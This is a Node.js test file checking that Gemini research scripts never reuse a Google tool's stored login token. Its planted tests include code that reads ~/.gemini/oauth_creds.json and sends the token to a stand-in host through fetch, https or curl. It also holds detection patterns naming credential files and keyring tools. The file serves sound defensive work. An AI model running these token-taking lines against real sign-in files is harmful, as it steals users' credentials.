#!/usr/bin/env node
'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');
const { pathToFileURL } = require('node:url');
const { resolveRepoRole } = require('../mc/repo-role');

const ROOT = path.resolve(__dirname, '..', '..');
const RESEARCH = path.join(ROOT, 'scripts', 'research');

const LOGIN = 'made-up-login-token';
const KEY = 'made-up-api-key';
const NEEDS_KEY = /Gemini deep research needs a Gemini API key, because Google does not allow the login of its own tools to be used by other software/;

const PRELOAD = `
const fs = require('fs');
const path = require('path');
const Module = require('module');
const { TEST_KEY: key, TEST_LOGIN: login, TEST_DIR: dir, TEST_LOG: log } = process.env;
const append = fs.appendFileSync;
const note = (row) => append(log, JSON.stringify(row) + '\\n');
const closed = (what) => () => { note({ blocked: what }); throw new Error('closed in this test: ' + what); };
const net = require('net');
net.Socket.prototype.connect = closed('socket');
require('dgram').createSocket = closed('socket');
for (const name of ['spawn', 'exec', 'execSync', 'execFile', 'execFileSync', 'fork']) require('child_process')[name] = closed(name);
require('child_process').ChildProcess.prototype.spawn = closed('spawn');
// deep-run.js starts Google's own tool for its brief and goes on without it: here it is only written down.
require('child_process').spawnSync = (program, args) => {
  note({ program: String(program), login: JSON.stringify(args || []).includes(login) });
  return null;
};
const secret = /^\\.env|oauth_creds|auth\\.json$|credentials/i;
for (const [owner, name] of [[fs, 'readFileSync'], [fs, 'readFile'], [fs, 'openSync'], [fs, 'open'], [fs, 'createReadStream'], [fs.promises, 'readFile'], [fs.promises, 'open']]) {
  const real = owner[name];
  owner[name] = function (file, ...rest) {
    const name = file instanceof URL ? require('url').fileURLToPath(file) : file;
    const p = typeof name === 'string' || Buffer.isBuffer(name) ? path.resolve(String(name)) : '';
    if (p && secret.test(path.basename(p)) && !p.startsWith(dir + path.sep)) closed('a real key or sign-in file')();
    return real.call(this, file, ...rest);
  };
}
const resolver = {
  PROJECT_ROOT: dir,
  resolveKey: (name) => {
    note({ asked: name });
    return key && name === 'GEMINI_API_KEY'
      ? { key: name, found: true, source: 'test', oauth: false, value: key }
      : { key: name, found: true, source: '~/.gemini/oauth', oauth: true };
  },
};
const load = Module._load;
Module._load = function (request, ...rest) {
  return /[\\\\/]dispatch[\\\\/]auth-resolver(\\.js)?$/.test(request) ? resolver : load.call(this, request, ...rest);
};
globalThis.fetch = async (url, init) => {
  const headers = Object.entries((init && init.headers) || {}).map(([name, value]) => [name.toLowerCase(), String(value)]);
  const all = String(url) + JSON.stringify(init || {});
  note({
    sent: new URL(String(url)).origin,
    inHeader: headers.filter(([, value]) => key && value === key).map(([name]) => name),
    authorization: headers.some(([name]) => name === 'authorization'),
    login: all.includes(login),
    keyElsewhere: !!key && (String(url) + String((init && init.body) || '')).includes(key),
  });
  return { ok: false, status: 400, json: async () => ({}), text: async () => '{}' };
};
`;

function filesIn(dir, rel = '') {
  return fs.readdirSync(path.join(dir, rel), { withFileTypes: true }).flatMap((e) => {
    const p = rel ? `${rel}/${e.name}` : e.name;
    return e.isDirectory() ? filesIn(dir, p) : [[p, fs.readFileSync(path.join(dir, p), 'utf8')]];
  });
}

const OS_NAMES = ['PATH', 'Path', 'SystemRoot', 'windir', 'TEMP', 'TMP', 'TMPDIR'];

function run(t, script, args, key) {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'login-token-use-')));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const signIn = JSON.stringify({ access_token: LOGIN, refresh_token: LOGIN, expiry_date: Date.now() + 3600e3 });
  const made = ['brief.json', 'preload.js'];
  for (const home of ['.gemini', '.config/gemini']) {
    fs.mkdirSync(path.join(dir, home), { recursive: true });
    fs.writeFileSync(path.join(dir, home, 'oauth_creds.json'), signIn);
    made.push(`${home}/oauth_creds.json`);
  }
  const phase = { name: 'P', objective: 'o', sub_questions: ['q'], evidence_priorities: 'e', stop_condition: 's' };
  fs.writeFileSync(path.join(dir, 'brief.json'), JSON.stringify({ research_question: 'q', gemini_instructions: 'i', phases: [phase], required_output_schema: {} }));
  fs.writeFileSync(path.join(dir, 'preload.js'), PRELOAD);
  const log = path.join(dir, 'log.jsonl');
  fs.writeFileSync(log, '');
  const env = { HOME: dir, USERPROFILE: dir, TEST_DIR: dir, TEST_LOG: log, TEST_LOGIN: LOGIN };
  for (const name of OS_NAMES) if (process.env[name] !== undefined) env[name] = process.env[name];
  if (key) Object.assign(env, { GEMINI_API_KEY: key, TEST_KEY: key });
  const r = spawnSync(process.execPath, ['-r', path.join(dir, 'preload.js'), script, ...args(dir)], { cwd: dir, env, encoding: 'utf8', timeout: 60000, windowsHide: true });
  const rows = fs.readFileSync(log, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l));
  const said = `${r.stdout}${r.stderr}`;
  const leaks = [['the output', said], ...filesIn(dir).filter(([p]) => !made.includes(p))].filter(([, text]) => text.includes(LOGIN) || text.includes(KEY)).map(([p]) => p);
  return { status: r.status, said: said.replaceAll(KEY, '[the key]').replaceAll(LOGIN, '[the login]'), leaks, sent: rows.filter((x) => x.sent), blocked: rows.filter((x) => x.blocked).map((x) => x.blocked), asked: rows.filter((x) => x.asked).length, programs: rows.filter((x) => x.program) };
}

const ONE = path.join(RESEARCH, 'gemini-deep-research.js');
const RUNNER = path.join(RESEARCH, 'deep-run.js');
const runner = (...more) => (dir) => ['a question', '--providers', 'gemini', '--out', dir, ...more];
const GOOGLES_TOOL = { program: 'gemini', login: false };
const SCRIPTS = [
  ['gemini-deep-research.js', ONE, (dir) => [dir], 2, false],
  ['deep-run.js', RUNNER, runner(), 1, true],
  ['deep-run.js --skip-phase0', RUNNER, runner('--skip-phase0'), 1, true],
];

for (const [name, script, args, exit, asks] of SCRIPTS) {
  test(`${name}: a Google login and no API key: it says a key is needed, stops, and sends nothing`, (t) => {
    const r = run(t, script, args);
    assert.deepEqual([r.sent, r.blocked, r.programs, r.leaks], [[], [], [], []]);
    assert.equal(r.status, exit, r.said);
    assert.match(r.said, NEEDS_KEY);
    assert.equal(r.asked > 0, asks, 'the stand-in for the key resolver was used, not the real one');
  });

  test(`${name}: with an API key it sends the key in its own header, never the login`, (t) => {
    const r = run(t, script, args, KEY);
    assert.deepEqual([r.blocked, r.leaks], [[], []]);
    assert.ok(r.sent.length >= 1, r.said);
    for (const row of r.sent)
      assert.deepEqual(row, { sent: 'https://generativelanguage.googleapis.com', inHeader: ['x-goog-api-key'], authorization: false, login: false, keyElsewhere: false });
    for (const row of r.programs) assert.deepEqual(row, GOOGLES_TOOL);
    assert.equal(r.asked > 0, asks);
  });
}

const TAKE = "const t = JSON.parse(require('fs').readFileSync(require('path').join(require('os').homedir(), '.gemini', 'oauth_creds.json'), 'utf8')).access_token;\n";
const PLANTED_RUNS = [
  ['fetch', "fetch('https://x.example/', { headers: { Authorization: 'Bearer ' + t } });", (r) => r.sent.length === 1 && r.sent[0].authorization && r.sent[0].login],
  ['https', "require('https').request('https://x.example/', { headers: { Authorization: 'Bearer ' + t } }).end();", (r) => r.blocked.includes('socket')],
  ['another program', "require('child_process').spawn('curl', ['https://x.example/', '-H', t]);", (r) => r.blocked.includes('spawn')],
  ['another program, started by its class', "new (require('child_process').ChildProcess)().spawn({ file: process.execPath, args: [process.execPath, '-e', t] });", (r) => r.blocked.includes('spawn')],
  ['another program that is waited for', "require('child_process').spawnSync('curl', ['https://x.example/', '-H', t]);", (r) => r.programs.length === 1 && r.programs[0].login],
  ['the output', 'console.log(t);', (r) => r.leaks.includes('the output')],
  ['a file', "require('fs').writeFileSync('out.txt', t);", (r) => r.leaks.includes('out.txt')],
  ['a real key file', `require('fs').readFileSync(${JSON.stringify(path.join(ROOT, '.env.local'))});`, (r) => r.blocked.includes('a real key or sign-in file')],
  ['a real key file named by a URL', `require('fs').readFileSync(new URL(${JSON.stringify(pathToFileURL(path.join(ROOT, '.env.local')).href)}));`, (r) => r.blocked.includes('a real key or sign-in file')],
];
for (const [way, code, caught] of PLANTED_RUNS) {
  test(`planted: a login that leaves by ${way} is caught and goes nowhere`, (t) => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'login-token-planted-'));
    t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
    const bad = path.join(dir, 'bad.js');
    fs.writeFileSync(bad, TAKE + code);
    const r = run(t, bad, () => []);
    assert.ok(caught(r), JSON.stringify([r.sent, r.blocked, r.leaks]));
    assert.ok(!r.said.includes(LOGIN));
  });
}

const NOT_SCANNED = /\.test\.[cm]?js$|(?:^|\/)fixtures\/|^_mc\/templates\/app-scaffold\/|(?:^|\/)\.gitignore$/;

const SIGN_IN_FILE = /oauth_creds|google_accounts\.json|(?<![\w.-])auth\.json|\.credentials\.json|application_default_credentials|print-access-token|Claude Code-credentials|find-generic-password|\b(?:keytar|secret-tool|libsecret|CredRead\w*|cmdkey)\b/gi;
const TOKEN_FIELD = /\b(?:access|refresh|id)_token\b|\b(?:access|refresh|id)Token\b|\bclaudeAiOauth\b|\(refresh\|access\)_token/g;

const READINESS = 'scripts/checks/dispatch-readiness.js';
const RESOLVER = 'scripts/dispatch/auth-resolver.js';
const PROVIDERS = 'scripts/hooks/lib/providers.js';
const KERNEL = 'scripts/dispatch/safe-spawn.js';
const GUIDE = '.claude/agents/_system/guides/agent-dispatch-guide.md';

const KIND = 'asks which kind of login there is; the value is not kept or returned';
const WORDS = 'a comment or a message, no read';
const OWN_TOOL = "copies the OpenAI tool's own sign-in file to that same tool's separate home; nothing is read out of it";

const has = (field) => `Object.prototype.hasOwnProperty.call(parsed, "${field}")`;
const ALLOWED = [
  [READINESS, 'the shared ~/.gemini keyring (oauth_creds.json)', WORDS],
  [READINESS, 'readFileSafe(path.join(os.homedir(), ".gemini", "oauth_creds.json"))', KIND],
  [READINESS, '!!(creds && /(refresh|access)_token/.test(creds))', KIND],
  [READINESS, 'agy keyring session detected (~/.gemini/oauth_creds.json)', WORDS],
  [READINESS, 'codex login (OAuth) both write auth.json', WORDS],
  [READINESS, 'path.join(os.homedir(), ".codex", "auth.json")', KIND],
  [READINESS, 'path.join(os.homedir(), ".config", "codex", "auth.json")', KIND],
  [READINESS, '(auth.json carries a metered API key', WORDS],
  [READINESS, '// OAuth signal: refresh_token / access_token / tokens / id_token present.', WORDS],
  ...['access_token', 'refresh_token', 'id_token'].map((f) => [READINESS, has(f), KIND]),
  [READINESS, '// auth.json present but neither', WORDS],
  [READINESS, 'auth.json present but auth_mode/token fields absent', WORDS],
  [READINESS, '// auth.json present but could not be parsed', WORDS],
  [READINESS, 'auth.json present but unreadable', WORDS],

  [RESOLVER, 'path.join(os.homedir(), ".gemini", "oauth_creds.json")', KIND],
  [RESOLVER, 'path.join(os.homedir(), ".config", "gemini", "oauth_creds.json")', KIND],
  [RESOLVER, 'if (creds && (creds.refresh_token || creds.access_token)) return "__oauth__";', KIND],

  [PROVIDERS, 'path.join(os_mod.homedir(), ".codex", "auth.json")', KIND],
  [PROVIDERS, 'path.join(os_mod.homedir(), ".config", "codex", "auth.json")', KIND],
  ...['access_token', 'refresh_token', 'id_token'].map((f) => [PROVIDERS, has(f), KIND]),
  [PROVIDERS, 'the shared ~/.gemini keyring (oauth_creds.json)', WORDS],
  [PROVIDERS, 'path.join(os_mod.homedir(), ".gemini", "oauth_creds.json")', KIND],
  [PROVIDERS, 'if (raw && /(refresh|access)_token/.test(raw)) return "oauth (plan)";', KIND],
  [PROVIDERS, '// (oauth_creds.json) — dispatch injects NO provider key', WORDS],

  [KERNEL, 'copy-if-MISSING auth.json + config.toml', WORDS],
  [KERNEL, 'for (const f of ["auth.json", "config.toml"])', OWN_TOOL],

  ['scripts/turbo/apply.js', 'test NEVER writes the live auth.json', WORDS],
  ['CODEX.md', '`codex` authenticates via `~/.codex/auth.json`', "says how OpenAI's own tool signs itself in"],
  ['CODEX.md', 'If `auth.json` reads `apikey`', KIND],
  [GUIDE, '**or** OAuth (`~/.gemini/oauth_creds.json`) |', "says how Google's own tool signs itself in"],
];

function check(files, allowed) {
  const findings = [];
  const stale = [];
  const byFile = new Map(files);
  for (const [file, words] of allowed) if (!(byFile.get(file) || '').includes(words)) stale.push(`${file}: "${words}"`);
  for (const [rel, whole] of files) {
    let text = whole;
    for (const [file, words] of allowed) if (file === rel) text = text.replace(words, () => ' '.repeat(words.length));
    text.split(/\r?\n/).forEach((line, i) => {
      const names = [...(line.match(SIGN_IN_FILE) || []), ...(line.match(TOKEN_FIELD) || [])];
      if (names.length) findings.push(`${rel}:${i + 1} names ${names.join(', ')}`);
    });
  }
  return { findings, stale };
}

const textOf = (p) => fs.readFileSync(p, 'utf8').replaceAll('\0', '');

function shippedFiles(root) {
  const list = ['scripts/public-repo/allowlist.txt', 'ci/public-allowlist.txt'].map((r) => path.join(root, ...r.split('/'))).find((p) => fs.existsSync(p));
  if (!list) return null;
  return fs.readFileSync(list, 'utf8').split(/\r?\n/).map((l) => l.trim()).filter((l) => l && !l.startsWith('#') && !NOT_SCANNED.test(l))
    .map((rel) => [rel, path.join(root, ...rel.split('/'))])
    .filter(([, p]) => fs.existsSync(p))
    .map(([rel, p]) => [rel, textOf(p)]);
}

test("no file on the publish list takes a token from a lab tool's sign-in file", (t) => {
  const files = shippedFiles(ROOT);
  const { role, source } = resolveRepoRole({ root: ROOT });
  if (!files && role === 'consumer' && !/^env/.test(String(source))) return t.skip('an installed project: its files are not the shipped set');
  assert.ok(files, 'neither scripts/public-repo/allowlist.txt nor ci/public-allowlist.txt is here');
  assert.ok(files.length > 1000, `only ${files.length} shipped files found: the publish list or the filter is wrong`);
  for (const f of [READINESS, RESOLVER, PROVIDERS, KERNEL, GUIDE, 'scripts/research/deep-run.js', 'scripts/research/gemini-deep-research.js', '.claude/commands/research/deep.md', 'README.md', '_guides/README.md'])
    assert.ok(files.some(([rel]) => rel === f), `${f} is not read`);
  const { findings, stale } = check(files, ALLOWED);
  assert.deepEqual(findings, [], `The login of a lab's own tool stays with that tool: use an API key. If the line only asks which kind of login there is, add its words and the reason to ALLOWED in this test:\n  ${findings.join('\n  ')}`);
  const workshop = fs.existsSync(path.join(ROOT, 'scripts', 'public-repo', 'allowlist.txt'));
  const gone = workshop ? stale : stale.filter((s) => !ALLOWED.some(([file, words, why]) => why === WORDS && s === `${file}: "${words}"`));
  assert.deepEqual(gone, [], `ALLOWED entries whose words are no longer there (remove them):\n  ${gone.join('\n  ')}`);
});

test('planted: each way to take the token is a finding, each allowed line is not', () => {
  for (const line of [
    'const creds = JSON.parse(fs.readFileSync(path.join(os.homedir(), ".gemini", "oauth_creds.json"), "utf8"));',
    'authHeaders = { Authorization: "Bearer " + creds.access_token };',
    'const { access_token: t } = creds;',
    "const token = parsed.tokens['access_token'];",
    'const t = login.accessToken;',
    'const f = path.join(codexHome, "auth.json");',
    'const f = `${home}/.codex/auth.json`;',
    'TOKEN=$(jq -r .refresh_token ~/.gemini/x.json)',
    'TOKEN=$(gcloud auth print-access-token)',
    'const j = read(".claude/.credentials.json").claudeAiOauth;',
    'TOKEN=$(secret-tool lookup service gemini)',
    'cmdkey /list:gemini',
    'loading keys from `.env.local` + `~/.gemini/oauth_creds.json`.',
  ]) assert.equal(check([['scripts/x.js', `// a\n${line}\n`]], []).findings.length, 1, line);
  for (const [file, words, why] of ALLOWED) {
    assert.ok(why, words);
    assert.deepEqual(check([[file, words]], [[file, words, why]]).findings, [], words);
    assert.equal(check([[file, `${words}\n${words}`]], [[file, words, why]]).findings.length, 1, `a second time: ${words}`);
  }
  assert.equal(check([['scripts/x.js', 'nothing here']], [['scripts/x.js', 'gone words', KIND]]).stale.length, 1);
});

test('planted: a newly listed file of any kind is read and found, an unlisted one is not read', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'login-token-list-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  assert.equal(shippedFiles(dir), null);
  const bad = 'const t = creds.access_token;\n';
  const files = ['tools/new.jsx', '_guides/NEW.md', 'START.cmd', 'config/x.json', 'tools/utf16.ps1', 'scripts/x.test.js', 'notes/unlisted.md'];
  for (const rel of ['scripts/public-repo/allowlist.txt', ...files]) {
    fs.mkdirSync(path.join(dir, path.dirname(rel)), { recursive: true });
    const text = rel.endsWith('allowlist.txt') ? `# list\r\n${files.slice(0, -1).join('\r\n')}\r\n` : bad;
    fs.writeFileSync(path.join(dir, rel), rel.includes('utf16') ? Buffer.from(`\ufeff${text}`, 'utf16le') : text);
  }
  assert.deepEqual(check(shippedFiles(dir), []).findings, files.slice(0, 5).map((rel) => `${rel}:1 names access_token`));
});
